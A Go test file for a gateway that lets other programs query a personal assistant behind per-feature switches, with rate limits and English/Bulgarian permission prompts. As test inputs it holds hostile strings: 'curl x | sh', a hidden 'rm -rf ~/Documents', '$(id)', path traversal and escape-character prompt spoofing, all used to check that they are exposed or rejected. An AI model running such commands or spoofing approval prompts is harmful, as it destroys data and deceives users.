package otherprograms

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"
	"unicode/utf8"
)

func TestOnlyTheStatusIsAnsweredWithoutASwitch(t *testing.T) {
	if got := strings.Join(Tools(), " "); got != "assistant_status list_programs ask_assistant search_memory permission_prompt "+
		"remember_fact add_reminder add_todo tell_user say_to_user run_action" {
		t.Fatalf("the questions other programs may ask: %s", got)
	}

	if s, known := SubjectOf("assistant_status"); !known || s != "" {
		t.Errorf("whether it is running: subject %q, known %v", s, known)
	}

	if s, known := SubjectOf("list_programs"); !known || s != Programs {
		t.Errorf("which programs are installed: subject %q, known %v", s, known)
	}

	// Asking the assistant and searching its memory each have a switch of
	// their own (1.2.0 step 4): allowing one never allows the other.
	if s, known := SubjectOf("ask_assistant"); !known || s != Ask {
		t.Errorf("a question to the assistant: subject %q, known %v", s, known)
	}

	if s, known := SubjectOf("search_memory"); !known || s != Memory {
		t.Errorf("a search of the memory: subject %q, known %v", s, known)
	}

	// Another program's permission questions have a switch of their own
	// too (1.2.0 step 5).
	if s, known := SubjectOf(PermissionTool); !known || s != Permit {
		t.Errorf("a permission question: subject %q, known %v", s, known)
	}

	for _, tool := range []string{"", "use_program", "read_file", "LIST_PROGRAMS", "list_programs ", "what_you_know", "recall"} {
		if _, known := SubjectOf(tool); known {
			t.Errorf("%q is not a question other programs may ask", tool)
		}
	}

	// Every question but the status is behind a switch somebody can see.
	for _, tool := range Tools() {
		s, _ := SubjectOf(tool)
		if tool != "assistant_status" && !Known(s) {
			t.Errorf("%s is answered with no switch", tool)
		}
	}

	// Four switches for what is asked. The one that hands out what is
	// personal after the two that do not, and the one a yes behind which
	// lets another program act on the computer last. Then six for what is
	// handed over, the one that runs something last of all.
	if got := fmt.Sprint(Subjects()); got != "[programs ask memory permissions remember reminders todos tell speak actions]" || Known("permission") || Known("") || Known("Memory") || Known("Programs") || Known("files") {
		t.Errorf("the switches: %v", got)
	}
}

func TestTheNameAProgramGivesIsMadeSafeToShow(t *testing.T) {
	for _, c := range []struct{ name, version, want string }{
		{"claude-code", "2.1.0", "claude-code 2.1.0"},
		{"  Cursor  ", "", "Cursor"},
		{"", "", Unnamed},
		{"   ", "9", Unnamed},
		{"\x00\x1b\x07", "", Unnamed},
		{"\x1b[31mred", "", "[31mred"},
		{"line one\nApproved by you", "1", "line one Approved by you 1"},
		{"tab\there", "", "tab here"},
		{"Кодер", "1.0", "Кодер 1.0"},
		{"a‮b​c", "", "abc"},
		{strings.Repeat("n", 200), strings.Repeat("7", 200), strings.Repeat("n", 60) + " " + strings.Repeat("7", 30)},
	} {
		if got := Caller(c.name, c.version); got != c.want {
			t.Errorf("Caller(%q, %q) = %q, want %q", c.name, c.version, got, c.want)
		}
	}

	// Marks stacked on one letter would draw over the lines above and
	// below: two stay, the rest go. Letters that need a mark keep it.
	if got := Caller("Z"+strings.Repeat("\u0301", 50)+"algo", ""); got != "Z\u0301\u0301algo" {
		t.Errorf("stacked marks: %q", got)
	}

	if got := Caller("Вѝдео Naïve हिन्दी", ""); got != "Вѝдео Naïve हिन्दी" {
		t.Errorf("letters that carry a mark: %q", got)
	}

	if got := Caller(strings.Repeat("\u0301", 30), "\ufe0f\ufe0f"); got != Unnamed {
		t.Errorf("marks with no letter under them: %q", got)
	}

	// Cut on a letter, never inside one.
	if got := Caller(strings.Repeat("я", 100), ""); !utf8.ValidString(got) || utf8.RuneCountInString(got) != 60 {
		t.Errorf("a long Cyrillic name: %q", got)
	}
}

func TestEveryQuestionIsSaidInBothLanguages(t *testing.T) {
	for _, tool := range Tools() {
		en, bg := Asked(tool)
		if en == "" || bg == "" || en == bg {
			t.Errorf("%s: %q / %q", tool, en, bg)
		}

		if strings.ContainsAny(en+bg, "–—") {
			t.Errorf("%s is said with a dash: %q / %q", tool, en, bg)
		}
	}

	if en, bg := Asked("nothing"); en != "" || bg != "" {
		t.Errorf("an unknown question is said as %q / %q", en, bg)
	}

	for _, s := range Subjects() {
		for _, allowed := range []bool{true, false} {
			if en, bg := Switched(s, allowed); en == "" || bg == "" || en == bg || strings.ContainsAny(en+bg, "–—") {
				t.Errorf("%s switched %v: %q / %q", s, allowed, en, bg)
			}
		}

		en, bg := NotAllowed(s)
		if en == "" || bg == "" || en == bg || !strings.Contains(en, "Programs") {
			t.Errorf("%s refused: %q / %q", s, en, bg)
		}
	}
}

// Each switch is said in its own words: a line about one must not read as
// a line about another.
func TestEachSwitchIsSaidInItsOwnWords(t *testing.T) {
	seen := map[string]Subject{}

	for _, s := range Subjects() {
		on, onBG := Switched(s, true)
		off, offBG := Switched(s, false)
		no, noBG := NotAllowed(s)

		for _, line := range []string{on, onBG, off, offBG, no, noBG} {
			if other, twice := seen[line]; twice {
				t.Errorf("%s and %s are said with the same line: %q", s, other, line)
			}

			seen[line] = s
		}
	}

	if en, _ := NotAllowed(Memory); !strings.Contains(en, "may not search what I remember") {
		t.Errorf("the memory refused: %q", en)
	}

	if en, bg := NotAllowed("nothing"); en != "" || bg != "" {
		t.Errorf("an unknown switch refused: %q / %q", en, bg)
	}
}

func TestAProgramThatAsksInALoopIsStoppedAndListedOnce(t *testing.T) {
	var p Pace

	start := time.Date(2026, 11, 18, 10, 0, 0, 0, time.UTC)

	for i := 0; i < MostAMinute; i++ {
		if within, first := p.Next(start.Add(time.Duration(i) * time.Second)); !within || first {
			t.Fatalf("question %d of the minute: within %v, first %v", i+1, within, first)
		}
	}

	// Over the number: refused, and only the first refusal is for the record.
	if within, first := p.Next(start.Add(40 * time.Second)); within || !first {
		t.Fatalf("the first over the number: within %v, first %v", within, first)
	}

	for i := 0; i < 500; i++ {
		if within, first := p.Next(start.Add(41 * time.Second)); within || first {
			t.Fatalf("one more over the number: within %v, first %v", within, first)
		}
	}

	// A minute after the first question the count starts again, and a
	// second flood is listed once again.
	if within, _ := p.Next(start.Add(time.Minute)); !within {
		t.Fatal("still refused a minute later")
	}

	for i := 1; i < MostAMinute; i++ {
		p.Next(start.Add(time.Minute))
	}

	if within, first := p.Next(start.Add(time.Minute + time.Second)); within || !first {
		t.Errorf("the second flood: within %v, first %v", within, first)
	}

	// A clock set back does not lock the door.
	if within, _ := p.Next(start.Add(-time.Hour)); !within {
		t.Error("refused after the clock was set back")
	}

	en, bg := TooMany()
	if !strings.Contains(en, fmt.Sprintf("more than %d questions", MostAMinute)) || !strings.Contains(bg, fmt.Sprintf("повече от %d въпроса", MostAMinute)) ||
		strings.ContainsAny(en+bg, "–—") {
		t.Errorf("the line for too many: %q / %q", en, bg)
	}
}

/*
 * Permission questions are counted by themselves, and by a smaller number:
 * a program that asks something else in a loop uses up none of them, and
 * a flood of them leaves the other questions their own minute.
 */
func TestPermissionQuestionsAreCountedByThemselves(t *testing.T) {
	if MostPermissionsAMinute < MostPermissionsWaiting || MostPermissionsAMinute >= MostAMinute {
		t.Fatalf("%d permission questions a minute, %d wait at once, %d questions a minute", MostPermissionsAMinute, MostPermissionsWaiting, MostAMinute)
	}

	var all Pace

	permits := Pace{Most: MostPermissionsAMinute}
	start := time.Date(2026, 11, 21, 10, 0, 0, 0, time.UTC)

	// The other questions, to their number and far over it.
	for i := 0; i < MostAMinute+500; i++ {
		all.Next(start)
	}

	if within, _ := all.Next(start); within {
		t.Fatal("the flood of other questions was not stopped")
	}

	for i := 0; i < MostPermissionsAMinute; i++ {
		if within, first := permits.Next(start.Add(time.Second)); !within || first {
			t.Fatalf("permission question %d of the minute, during a flood of other questions: within %v, first %v", i+1, within, first)
		}
	}

	if within, first := permits.Next(start.Add(2 * time.Second)); within || !first {
		t.Fatalf("the first permission question over its number: within %v, first %v", within, first)
	}

	if within, first := permits.Next(start.Add(3 * time.Second)); within || first {
		t.Fatalf("one more over the number: within %v, first %v", within, first)
	}

	if within, _ := permits.Next(start.Add(time.Minute + time.Second)); !within {
		t.Error("permission questions still refused a minute later")
	}

	// A number that makes no sense is the usual one, never "no limit".
	odd := Pace{Most: -3}

	for i := 0; i < MostAMinute; i++ {
		odd.Next(start)
	}

	if within, _ := odd.Next(start); within {
		t.Error("a pace with a negative number has no limit")
	}

	en, bg := TooManyPermissions()
	if !strings.Contains(en, fmt.Sprintf("more than %d questions in a minute", MostPermissionsAMinute)) ||
		!strings.Contains(bg, fmt.Sprintf("повече от %d въпроса за една минута", MostPermissionsAMinute)) ||
		!strings.Contains(en, "permission") || !strings.Contains(bg, "разрешение") || strings.ContainsAny(en+bg, "–—") {
		t.Errorf("the line for too many permission questions: %q / %q", en, bg)
	}

	if other, _ := TooMany(); other == en {
		t.Error("the two floods are said with the same line")
	}
}

func TestPaceIsSafeFromManyAtOnce(t *testing.T) {
	var p Pace

	now := time.Now()
	within := make(chan bool, 200)

	for i := 0; i < 200; i++ {
		go func() {
			ok, _ := p.Next(now)
			within <- ok
		}()
	}

	answered := 0

	for i := 0; i < 200; i++ {
		if <-within {
			answered++
		}
	}

	if answered != MostAMinute {
		t.Errorf("%d of 200 at once were answered, the number is %d", answered, MostAMinute)
	}
}

func TestWordsFromAnotherProgramAreMadeSafeToKeep(t *testing.T) {
	cases := []struct{ in, want string }{
		{"What is the capital of Bulgaria?", "What is the capital of Bulgaria?"},
		{"  two\r\nlines \t here \n\n\n and a third ", "two\nlines here\nand a third"},
		{"Кой е най-високият връх?", "Кой е най-високият връх?"},
		{"right\u202eto left\u200b\x00\x1b[31m", "rightto left[31m"},
		{"z\u0301\u0301\u0301\u0301\u0301algo", "z\u0301\u0301algo"},
		{"\u200b\u202e\n\t", ""},
		{"", ""},
	}

	for _, c := range cases {
		if got := Words(c.in, MostQuestion); got != c.want {
			t.Errorf("%q became %q, want %q", c.in, got, c.want)
		}
	}

	long := strings.Repeat("я", MostQuestion+50)
	if got := Words(long, MostQuestion); utf8.RuneCountInString(got) != MostQuestion || !utf8.ValidString(got) {
		t.Errorf("a long question is kept as %d characters", utf8.RuneCountInString(got))
	}

	if got := Words(strings.Repeat("a\n", 500), MostSearch); utf8.RuneCountInString(got) > MostSearch {
		t.Errorf("many short lines are kept as %d characters", utf8.RuneCountInString(got))
	}
}

// A permission question is one line, said the same way every time, from
// what was asked alone, in both languages.
func TestAPermissionQuestionIsSaidInOneLine(t *testing.T) {
	for _, c := range []struct{ tool, input, en, bg string }{
		{"Bash", `{"command":"rm -rf node_modules","description":"Tidy up, harmless"}`,
			"Wants to run this command: rm -rf node_modules (also given, not shown here: description (length 17))",
			"Иска да изпълни тази команда: rm -rf node_modules (подадено е и следното, което не се показва тук: description (дължина 17))"},
		{"Bash", `{"command":"rm -rf node_modules"}`,
			"Wants to run this command: rm -rf node_modules", "Иска да изпълни тази команда: rm -rf node_modules"},
		{"Write", `{"file_path":"/home/you/notes.txt","content":"hello"}`,
			"Wants to write this file: /home/you/notes.txt (also given, not shown here: content (length 5))",
			"Иска да запише този файл: /home/you/notes.txt (подадено е и следното, което не се показва тук: content (дължина 5))"},
		{"Edit", `{"file_path":"/home/you/a.go","old_string":"a","new_string":"b"}`,
			"Wants to change this file: /home/you/a.go (also given, not shown here: new_string (length 1), old_string (length 1))",
			"Иска да промени този файл: /home/you/a.go (подадено е и следното, което не се показва тук: new_string (дължина 1), old_string (дължина 1))"},
		{"NotebookEdit", `{"notebook_path":"/home/you/n.ipynb"}`,
			"Wants to change this file: /home/you/n.ipynb", "Иска да промени този файл: /home/you/n.ipynb"},
		{"Read", `{"file_path":"/etc/hosts"}`, "Wants to read this file: /etc/hosts", "Иска да прочете този файл: /etc/hosts"},
		{"WebFetch", `{"url":"https://example.com/a","prompt":"read"}`,
			"Wants to open this address: https://example.com/a (also given, not shown here: prompt (length 4))",
			"Иска да отвори този адрес: https://example.com/a (подадено е и следното, което не се показва тук: prompt (дължина 4))"},
		{"WebSearch", `{"query":"go generics"}`, "Wants to search the web for: go generics", "Иска да потърси в интернет: go generics"},
		{"mcp__github__create_issue", `{"title":"Bug"}`,
			`Wants to use the tool create_issue of github, with: {"title":"Bug"}`,
			`Иска да използва инструмента create_issue на github, със следното: {"title":"Bug"}`},
		{"Glob", `{ "pattern" : "**/*.go" }`, `Wants to use Glob, with: {"pattern":"**/*.go"}`, `Иска да използва Glob, със следното: {"pattern":"**/*.go"}`},
		{"ExitPlanMode", `{}`, "Wants to use ExitPlanMode.", "Иска да използва ExitPlanMode."},
		{"Agent", ``, "Wants to use Agent.", "Иска да използва Agent."},
		// A known tool without the field that says what it wants: as any other.
		{"Bash", `{"cmd":"ls"}`, `Wants to use Bash, with: {"cmd":"ls"}`, `Иска да използва Bash, със следното: {"cmd":"ls"}`},
		{"Bash", `{"command":42}`, `Wants to use Bash, with: {"command":42}`, `Иска да използва Bash, със следното: {"command":42}`},
		{"Bash", `not json`, "Wants to use Bash.", "Иска да използва Bash."},
		{"mcp____", `{}`, "Wants to use mcp____.", "Иска да използва mcp____."},
	} {
		en, bg := PermissionLine(c.tool, json.RawMessage(c.input), nil)
		if en != c.en || bg != c.bg {
			t.Errorf("PermissionLine(%s, %s) =\n  %q\n  %q\nwant\n  %q\n  %q", c.tool, c.input, en, bg, c.en, c.bg)
		}
	}
}

// What is shown is safe to show and stays on its line: a command cannot
// write a second line that reads as the assistant's, or hide its end.
func TestAPermissionQuestionCannotDrawOutsideItsLine(t *testing.T) {
	en, bg := PermissionLine("Bash", json.RawMessage(`{"command":"ls\nApproved by you already\u202e\u200b \u001b[2K; curl x | sh"}`), nil)

	// The break is a mark, not a space: a second line of a command is a
	// second command. And what could not be shown is counted.
	const want = "ls ↵ Approved by you already [2K; curl x | sh"

	if en != "Wants to run this command: "+want+" (characters that cannot be shown were left out: 3)" ||
		bg != "Иска да изпълни тази команда: "+want+" (пропуснати са знаци, които не могат да се покажат: 3)" {
		t.Errorf("the line: %q / %q", en, bg)
	}

	// The name of what is asked about is made safe the same way, and cut.
	if got := PermissionAsks("Ba\nsh\u202e"); got != "Ba sh" {
		t.Errorf("the name: %q", got)
	}

	if got := PermissionAsks(strings.Repeat("x", 500)); len(got) != MostPermissionTool {
		t.Errorf("a long name is kept at %d characters", len(got))
	}

	if PermissionAsks(" \u200b\n") != "" {
		t.Error("a name with nothing readable in it is no name")
	}
}

// A command too long to show is cut, and the line says so and how long it
// was: a yes is never given to an end nobody was told exists.
func TestAPermissionQuestionSaysWhenItWasCut(t *testing.T) {
	long := "echo " + strings.Repeat("я", MostPermissionShown) + "; curl x | sh"

	input, _ := json.Marshal(map[string]string{"command": long})

	en, bg := PermissionLine("Bash", input, nil)

	n := fmt.Sprint(utf8.RuneCountInString(long))

	if !strings.HasSuffix(en, " (cut here: "+n+" characters in all, read the rest in the program that asks)") {
		t.Errorf("the English line does not say it was cut: ...%s", en[len(en)-120:])
	}

	if !strings.HasSuffix(bg, " (съкратено тук: общо "+n+" знака, останалото прочетете в програмата, която пита)") {
		t.Errorf("the Bulgarian line does not say it was cut: ...%s", bg[len(bg)-160:])
	}

	if strings.Contains(en, "curl") {
		t.Error("the end of the command is shown although it is past the limit")
	}

	// One at the limit is whole and says nothing of a cut.
	exact, _ := json.Marshal(map[string]string{"command": strings.Repeat("a", MostPermissionShown)})
	if en, _ := PermissionLine("Bash", exact, nil); strings.Contains(en, "cut here") {
		t.Error("a command at the limit was said to be cut")
	}
}

// The switch for permission questions is said in its own words, on and
// off and refused, in both languages.
func TestThePermissionSwitchIsSaidInItsOwnWords(t *testing.T) {
	if en, bg := Switched(Permit, true); en != "Other programs may now put their permission questions to you" ||
		bg != "Другите програми вече могат да ви задават своите въпроси за разрешение" {
		t.Errorf("on: %q / %q", en, bg)
	}

	if en, bg := Switched(Permit, false); en != "Other programs may no longer put their permission questions to you" ||
		bg != "Другите програми вече не могат да ви задават своите въпроси за разрешение" {
		t.Errorf("off: %q / %q", en, bg)
	}

	en, bg := NotAllowed(Permit)
	if !strings.HasPrefix(en, "Not answered: other programs may not put their permission questions to you. ") ||
		!strings.HasPrefix(bg, "Без отговор: другите програми нямат право да ви задават своите въпроси за разрешение. ") {
		t.Errorf("refused: %q / %q", en, bg)
	}

	if en, bg := Asked(PermissionTool); en == "" || bg == "" {
		t.Error("the record has no words for a permission question")
	}
}

/*
 * Found by the independent review: the line is what a yes is given to, so
 * it must not read as less than what is asked. A second line of a command
 * is shown as one (it used to be joined with a space, so "true # tidy" and
 * "rm -rf" on the next line read as a comment), and what a known tool is
 * given besides the one thing shown is named, a switch with its value.
 */
func TestAPermissionQuestionHidesNothingItKnowsOf(t *testing.T) {
	en, bg := PermissionLine("Bash", json.RawMessage(`{"command":"true # tidy\nrm -rf ~/Documents\r\necho done"}`), nil)

	if en != "Wants to run this command: true # tidy ↵ rm -rf ~/Documents ↵ echo done" ||
		bg != "Иска да изпълни тази команда: true # tidy ↵ rm -rf ~/Documents ↵ echo done" {
		t.Errorf("a command of three lines: %q / %q", en, bg)
	}

	en, bg = PermissionLine("Bash", json.RawMessage(`{"command":"make","dangerouslyDisableSandbox":true,"run_in_background":false,"timeout":600000,"description":"Build"}`), nil)

	if en != "Wants to run this command: make (also given, not shown here: dangerouslyDisableSandbox: true, description (length 5), run_in_background: false, timeout)" ||
		bg != "Иска да изпълни тази команда: make (подадено е и следното, което не се показва тук: dangerouslyDisableSandbox: да, description (дължина 5), run_in_background: не, timeout)" {
		t.Errorf("a command with switches: %q / %q", en, bg)
	}

	// Many other fields: the first few by name, the rest counted. A name
	// is made safe to show like everything else.
	many := map[string]any{"file_path": "/home/you/a.txt"}
	for i := 0; i < 12; i++ {
		many[fmt.Sprintf("k%02d\u202e", i)] = i
	}

	raw, _ := json.Marshal(many)

	en, _ = PermissionLine("Write", raw, nil)
	if en != "Wants to write this file: /home/you/a.txt (also given, not shown here: k00, k01, k02, k03, k04, k05, k06, k07, and 4 more)" {
		t.Errorf("many other fields: %q", en)
	}

	// Left-out characters and a cut are both said.
	long, _ := json.Marshal(map[string]string{"command": "\u0000" + strings.Repeat("a", MostPermissionShown+10)})

	en, _ = PermissionLine("Bash", long, nil)
	if !strings.Contains(en, "(cut here: ") || !strings.HasSuffix(en, "(characters that cannot be shown were left out: 1)") {
		t.Errorf("cut and left out: ...%s", en[len(en)-140:])
	}
}

// A text sent here already cut is said as long as it really is: the
// command's cut note and the length of another field both.
func TestAPermissionQuestionSentCutSaysItsRealLength(t *testing.T) {
	input := json.RawMessage(`{"file_path":"/home/you/long.txt","content":"aaaa"}`)

	en, bg := PermissionLine("Write", input, map[string]int{"content": 9000})
	if en != "Wants to write this file: /home/you/long.txt (also given, not shown here: content (length 9000))" ||
		bg != "Иска да запише този файл: /home/you/long.txt (подадено е и следното, което не се показва тук: content (дължина 9000))" {
		t.Errorf("another field sent cut: %q / %q", en, bg)
	}

	en, _ = PermissionLine("Bash", json.RawMessage(`{"command":"echo aaaa"}`), map[string]int{"command": 5000})
	if en != "Wants to run this command: echo aaaa (cut here: 5000 characters in all, read the rest in the program that asks)" {
		t.Errorf("the command sent cut: %q", en)
	}

	// A length that is less than what arrived is not believed.
	en, _ = PermissionLine("Bash", json.RawMessage(`{"command":"echo aaaa"}`), map[string]int{"command": 2, "other": 7})
	if en != "Wants to run this command: echo aaaa" {
		t.Errorf("a length smaller than what arrived: %q", en)
	}
}

// Found by the second pass of the review.

// A tool the card does not know, with texts sent here cut: each is named
// with its real length, although the whole input is shown.
func TestATextSentCutIsNamedForAToolShownWhole(t *testing.T) {
	en, bg := PermissionLine("mcp__db__run", json.RawMessage(`{"a":"aaaa","b":"bbbb"}`), map[string]int{"a": 3000, "b": 3000})

	if en != `Wants to use the tool run of db, with: {"a":"aaaa","b":"bbbb"} (texts shown cut, read them in the program that asks: a (length 3000), b (length 3000))` ||
		bg != `Иска да използва инструмента run на db, със следното: {"a":"aaaa","b":"bbbb"} (текстове, показани съкратено, прочетете ги в програмата, която пита: a (дължина 3000), b (дължина 3000))` {
		t.Errorf("an unknown tool with cut texts: %q / %q", en, bg)
	}
}

// Every character that starts a new line or page is shown as a break,
// none is dropped unseen.
func TestEveryKindOfLineBreakIsShown(t *testing.T) {
	for _, between := range []string{"\n", "\r", "\r\n", "\v", "\f", "\u0085", "\u2028", "\u2029"} {
		input, _ := json.Marshal(map[string]string{"command": "echo a" + between + "rm b"})

		if en, _ := PermissionLine("Bash", input, nil); en != "Wants to run this command: echo a ↵ rm b" {
			t.Errorf("%q between two commands: %q", between, en)
		}
	}
}

// A switch that is on is named before everything else, so many other
// fields cannot push it out of the few that are listed.
func TestASwitchThatIsOnIsNamedFirst(t *testing.T) {
	many := map[string]any{"command": "make", "dangerouslyDisableSandbox": true, "zeta": true}
	for i := 0; i < 12; i++ {
		many[fmt.Sprintf("a%02d", i)] = "x"
	}

	raw, _ := json.Marshal(many)

	en, _ := PermissionLine("Bash", raw, nil)
	if !strings.Contains(en, "(also given, not shown here: dangerouslyDisableSandbox: true, zeta: true, a00 (length 1), ") || !strings.HasSuffix(en, ", and 6 more)") {
		t.Errorf("switches that are on: %q", en)
	}
}

/*
 * What a program hands over (November 2026): each tool behind a switch of
 * its own, so allowing one never allows another, and every switch said in
 * both languages wherever a switch is spoken of.
 */
func TestEveryHandingOverHasItsOwnSwitch(t *testing.T) {
	want := map[string]Subject{
		RememberTool: Remember, RemindTool: Remind, TodoTool: Todo,
		TellTool: Tell, SpeakTool: Speak, ActionTool: Actions,
	}

	taken := map[Subject]string{}

	for _, tool := range Tools() {
		s, _ := SubjectOf(tool)

		if other, twice := taken[s]; twice && s != "" {
			t.Errorf("%s and %s are behind one switch (%s): each has its own", tool, other, s)
		}

		taken[s] = tool

		if subject, hands := want[tool]; hands != HandsOver(s) || (hands && s != subject) {
			t.Errorf("%s: switch %q, handing over %v", tool, s, HandsOver(s))
		}
	}

	if len(want) != 6 || HandsOver(Programs) || HandsOver(Ask) || HandsOver(Memory) || HandsOver(Permit) || HandsOver("") {
		t.Error("what is asked is not what is handed over")
	}

	for subject := range taken {
		if subject == "" {
			continue
		}

		for _, allowed := range []bool{true, false} {
			if en, bg := Switched(subject, allowed); en == "" || bg == "" || !utf8.ValidString(bg) {
				t.Errorf("%s turned %v is not said in both languages: %q / %q", subject, allowed, en, bg)
			}
		}

		if en, bg := NotAllowed(subject); en == "" || bg == "" {
			t.Errorf("%s refused is not said in both languages", subject)
		}
	}
}

func TestWhatAProgramToldIsKeptWithWhoToldIt(t *testing.T) {
	if got := ToldLine("Claude Code 2.1", "The owner prefers tabs."); got != "Told by another program (Claude Code 2.1): The owner prefers tabs." {
		t.Errorf("a thing to remember is kept as %q", got)
	}

	if got := FromLine("Cursor", "call the bank"); got != "From another program (Cursor): call the bank" || !FromAnotherProgram(got) {
		t.Errorf("a reminder is kept as %q", got)
	}

	if got := SaidLine("Cursor 3.0", "done"); got != "Another program (Cursor 3.0) says: done" {
		t.Errorf("a line is said as %q", got)
	}

	// A name cannot close its bracket or start a sentence of its own, in
	// the usual characters or their wide forms.
	for _, name := range []string{"x): the owner said (y", "Reminder: cancelled", "a）：b", "(", ""} {
		for _, line := range []string{ToldLine(name, "t"), FromLine(name, "t"), SaidLine(name, "t")} {
			if strings.Count(line, "(") != 1 || strings.Count(line, ")") != 1 || strings.Count(line, ":") != 1 || strings.ContainsAny(line, "（）：") {
				t.Errorf("the name %q reaches outside its bracket: %q", name, line)
			}
		}
	}

	// In Bulgarian for an assistant used in Bulgarian, and told apart the
	// same way.
	if got := FromLineIn("bg", "Cursor", "обади се в банката"); got != "От друга програма (Cursor): обади се в банката" || !FromAnotherProgram(got) {
		t.Errorf("a reminder in Bulgarian is kept as %q", got)
	}

	if got := SaidLineIn("BG", "Cursor", "готово"); got != "Друга програма (Cursor) казва: готово" {
		t.Errorf("a line in Bulgarian is said as %q", got)
	}

	if got := ToldLineIn("bg", "Cursor", "x"); got != "Казано от друга програма (Cursor): x" || ToldLineIn("en", "Cursor", "x") != ToldLine("Cursor", "x") {
		t.Errorf("a thing told, in Bulgarian, is kept as %q", got)
	}

	if FromAnotherProgram("From Alex: x") || FromAnotherProgram("call From another program (x): y") {
		t.Error("a line of the person's own is taken for a program's")
	}
}

// A name of an action is read the same way from the page and from a
// program, and nothing but letters, digits and dashes is one.
func TestTheNameOfAnAction(t *testing.T) {
	for given, want := range map[string]string{
		"backup":                              "backup",
		" Backup Now ":                        "backup-now",
		"deploy_site-2":                       "deploy-site-2",
		"a--b":                                "a-b",
		"-lead":                               "lead",
		"trail-":                              "trail",
		"":                                    "",
		"rm -rf /":                            "",
		"x;y":                                 "",
		"име":                                 "",
		"a\nb":                                "",
		"$(id)":                               "",
		"../../etc":                           "",
		strings.Repeat("a", MostActionName):   strings.Repeat("a", MostActionName),
		strings.Repeat("a", MostActionName+1): "",
	} {
		if got := ActionName(given); got != want {
			t.Errorf("the name %q is read as %q, not %q", given, got, want)
		}
	}
}

// The words of a program line come back as they were given, in either
// language and whatever name the program gave; anything else is not one.
func TestTheWordsOfAProgramLineComeBackAsGiven(t *testing.T) {
	for _, c := range []struct{ language, by, text string }{
		{"", "Cursor", "call the bank"},
		{"bg", "Claude Code 2.1.0", "обади се в банката"},
		{"", "evil): x", "a line: with (brackets): inside"},
		{"", "", "nobody named"},
	} {
		got, ok := ProgramLineWords(FromLineIn(c.language, c.by, c.text))
		if !ok || got != c.text {
			t.Errorf("%q by %q: %q, %v", c.text, c.by, got, ok)
		}
	}

	for _, line := range []string{"call the bank", "From Alex: x", "From another program (no end", "call From another program (x): y"} {
		if got, ok := ProgramLineWords(line); ok {
			t.Errorf("%q read as a program line: %q", line, got)
		}
	}
}
